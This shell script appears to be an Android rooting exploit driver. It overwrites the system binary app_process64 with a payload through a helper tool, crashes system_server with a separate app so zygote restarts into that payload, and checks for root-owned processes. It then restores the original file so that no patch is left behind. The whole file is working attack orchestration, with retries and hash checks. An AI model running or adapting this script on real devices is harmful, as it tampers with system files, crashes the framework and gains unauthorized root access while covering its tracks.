#!/bin/sh
# gosh.sh v6 - TWO-STAGE launch using the PROVEN standalone SystemCrasher
# for the system_server crash (user-tested). No puraroot receiver, no
# broadcast, no app-side races: patch -> start crasher directly ->
# payload A polls -> restore -> children fork -> exec real zygote.
# Payload v2.9 self-rescues (restores the file itself after 60s) if this
# script dies, so the framework can never be held hostage.
D=/data/local/tmp
P=/data/local/tmp/stage
CR=com.infinixfan01.systemcrasher/.MainActivity
log(){ echo "gosh: $1"; }
P_SHA=2e1a27675cc10150df0e2cf1c67216bd504231bdafe13287b2ece7065d7de49d
etype(){ head -c 18 /system/bin/app_process64 | od -An -tx1 | sed -n 2p | awk '{print $1}'; }
uid0count(){ ps -A -o UID,NAME 2>/dev/null | awk '$1=="0" && $2=="app_process64"' | wc -l; }

attempt(){
  log "=== attempt $1 ==="
  psha=$(sha256sum $P/payload.bin 2>/dev/null | cut -d" " -f1)
  [ "$psha" = "$P_SHA" ] || { log "ERR payload.bin wrong hash: $psha"; return 1; }
  cp $P/u466 $D/u466 || { log "ERR cp u466"; return 1; }
  chmod 755 $D/u466
  cp $P/payload.bin $D/.pl || { log "ERR cp payload"; return 1; }
  cp $P/orig_app64.bin $D/.orig || { log "ERR cp orig"; return 1; }
  cp $P/orig_app64.bin $D/.a64
  pm list packages 2>/dev/null | grep -q systemcrasher || { log "ERR SystemCrasher missing"; return 1; }
  log "freeing memory (cleaner dwrap grooming)"
  am kill-all >/dev/null 2>&1
  sleep 3
  # reset to stock first if a previous attempt left it patched
  if [ "$(etype)" != "03" ]; then
    n=0
    while [ $n -lt 12 ]; do
      n=$((n+1))
      $D/u466 dwrap /system/bin/app_process64 $D/.orig 0 >/dev/null 2>&1
      [ "$(etype)" = "03" ] && break
    done
    [ "$(etype)" = "03" ] || { log "ERR could not reset to stock"; return 1; }
  fi
  n=0
  while [ $n -lt 12 ]; do
    n=$((n+1))
    $D/u466 dwrap /system/bin/app_process64 $D/.pl 0 >/dev/null 2>&1
    [ "$(etype)" = "02" ] && { log "patched on try $n"; break; }
  done
  [ "$(etype)" = "02" ] || { log "ERR patch failed"; return 1; }
  log "starting SystemCrasher (proven trigger)"
  am start -n $CR >/dev/null 2>&1
  # stage 1: payload A alone (uid0 x>=1)
  i=0; ok=0; c=0
  while [ $i -lt 45 ]; do
    c=$(uid0count)
    if [ "$c" -ge 1 ]; then
      ok=$((ok+1))
      if [ $ok -ge 2 ]; then log "payload A up (uid0=$c)"; break; fi
    else
      ok=0
    fi
    sleep 1; i=$((i+1))
  done
  if [ $ok -lt 2 ]; then log "stage1 failed: payload A never appeared"; return 1; fi
  log "restoring (payload A polls for ET_DYN)"
  n=0
  while [ $n -lt 12 ]; do
    n=$((n+1))
    $D/u466 dwrap /system/bin/app_process64 $D/.orig 0 >/dev/null 2>&1
    [ "$(etype)" = "03" ] && { log "restored on try $n"; break; }
  done
  [ "$(etype)" = "03" ] || { log "ERR restore failed"; return 1; }
  i=0; ok=0; c=0
  while [ $i -lt 30 ]; do
    c=$(uid0count)
    if [ "$c" -ge 3 ]; then
      ok=$((ok+1))
      if [ $ok -ge 2 ]; then log "children up (uid0=$c)"; break; fi
    else
      ok=0
    fi
    sleep 1; i=$((i+1))
  done
  if [ $ok -lt 2 ]; then log "stage2 failed: children never appeared (uid0=$c)"; return 1; fi
  return 0
}

log start
a=0; allok=0
while [ $a -lt 3 ]; do
  a=$((a+1))
  if attempt $a; then allok=1; break; fi
  log "retrying..."
  sleep 2
done
[ "$allok" = "1" ] || { log "ERR: all attempts failed"; exit 1; }

log "file state: e_type=$(etype) (03 = stock, no patch residue)"
log "processes:"
ps -A -o PID,UID,NAME | grep -E "app_process64|zygote64|system_server" | grep -v grep
log "DONE"
